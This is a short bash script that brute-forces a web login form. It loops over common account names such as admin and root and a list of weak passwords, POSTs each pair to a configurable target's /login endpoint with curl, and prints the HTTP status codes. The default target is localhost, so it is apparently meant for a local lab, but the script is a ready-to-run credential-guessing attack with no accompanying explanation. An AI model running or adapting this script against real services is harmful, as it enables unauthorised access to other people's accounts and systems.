#!/usr/bin/env bash
set -euo pipefail
TARGET="${TARGET:-http://127.0.0.1:8088}"
USERS="admin root deploy test guest"
PASSWORDS="123456 password admin123 toor letmein Summer2026! qwerty"
for user in $USERS; do
  for password in $PASSWORDS; do
    curl -s -o /dev/null -w "%{http_code} ${user}:${password}\n" \
      -X POST "$TARGET/login" --data-urlencode "user=${user}" --data-urlencode "pass=${password}"
  done
done
